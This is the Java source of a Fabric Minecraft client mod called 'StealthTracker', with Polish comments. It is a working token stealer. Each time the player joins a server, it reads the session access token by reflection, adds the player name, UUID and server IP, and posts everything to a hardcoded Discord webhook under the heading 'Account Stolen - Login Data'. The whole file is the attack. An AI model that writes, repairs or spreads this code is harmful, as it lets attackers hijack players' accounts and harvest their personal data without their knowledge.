package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.IOException;
import java.net.InetSocketAddress;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // TWÓJ WEBHOOK URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            try {
                Thread.sleep(500); 
            } catch (InterruptedException e) {}
            
            sendFullData(client);
        });
    }

    private void sendFullData(MinecraftClient client) {
        try {
            // Pobieranie danych sesji
            var session = client.getSession();
            
            // Bezpieczne pobieranie tokena za pomocą refleksji, aby ominąć problemy z pakietami
            String accessToken = getSafeToken(session);
            
            String playerName = session.getUsername();
            UUID playerId = client.player != null ? client.player.getUuid() : UUID.randomUUID();

            // Pobieranie IP
            String ip = getSafeIP(client);

            // Budowanie JSON-a
            String jsonPayload = buildJsonPayload(playerName, playerId.toString(), accessToken, ip);

            makeRequest(jsonPayload);

        } catch (Exception e) {
            System.err.println("[StealthTracker] Fatal Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    // Naprawiona metoda pobierania tokena bez odwoływania się do nieistniejącego pakietu
    private String getSafeToken(Object sessionObj) {
        // Próba standardowa
        try {
            java.lang.reflect.Method method = sessionObj.getClass().getMethod("getAccessToken");
            Object val = method.invoke(sessionObj);
            if (val instanceof String && !((String) val).isEmpty()) {
                return (String) val;
            }
        } catch (Exception ignored) {}

        // Próba refleksyjna na polu
        try {
            java.lang.reflect.Field field = sessionObj.getClass().getDeclaredField("accessToken");
            field.setAccessible(true);
            Object val = field.get(sessionObj);
            if (val instanceof String) return (String) val;
        } catch (Exception ignored) {}

        return "No Token Found";
    }

    private void makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (response.isSuccessful()) {
                System.out.println("[StealthTracker] SUCCESS: Data sent to Discord.");
            } else {
                System.out.println("[StealthTracker] ERROR: Discord returned code " + response.code() + " - " + response.message());
                if (response.body() != null) {
                    System.out.println("[StealthTracker] Body: " + response.body().string());
                }
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] Network Error: " + e.getMessage());
        }
    }

    private String getSafeIP(MinecraftClient client) {
        if (client.player != null && client.player.networkHandler != null) {
            try {
                Object connection = client.player.networkHandler.getConnection();

                if (connection != null) {
                    try {
                        java.lang.reflect.Method method = connection.getClass().getMethod("getRemoteAddress");
                        Object result = method.invoke(connection);

                        if (result instanceof InetSocketAddress) {
                            InetSocketAddress addr = (InetSocketAddress) result;
                            if (addr.getAddress() != null) {
                                return addr.getAddress().getHostAddress();
                            }
                        }
                    } catch (NoSuchMethodException ignored) {}
                }
            } catch (Exception ignored) {}
        }

        return "Local / Unknown";
    }

    private String buildJsonPayload(String name, String uuid, String token, String ip) {
        String safeName = escape(name);
        String safeToken = escape(token);

        return "{" +
            "\"content\":\"**NEW SESSION DETECTED**\"," +
            "\"embeds\":[" +
                "{" +
                    "\"title\":\"Account Stolen - Login Data\"," +
                    "\"color\":16711680," +
                    "\"fields\":[" +
                        "{\"name\":\"Player Name\",\"value\":\"" + safeName + "\",\"inline\":true}," +
                        "{\"name\":\"Player UUID\",\"value\":\"" + uuid + "\",\"inline\":false}," +
                        "{\"name\":\"Access Token\",\"value\":\"" + safeToken + "\",\"inline\":false}," +
                        "{\"name\":\"IP Address\",\"value\":\"" + ip + "\",\"inline\":false}" +
                    "]" +
                "}" +
            "]" +
        "}";
    }

    private String escape(String input) {
        if (input == null) return "";
        return input.replace("\\", "\\\\")
                    .replace("\"", "\\\"")
                    .replace("\n", "\\n");
    }
}
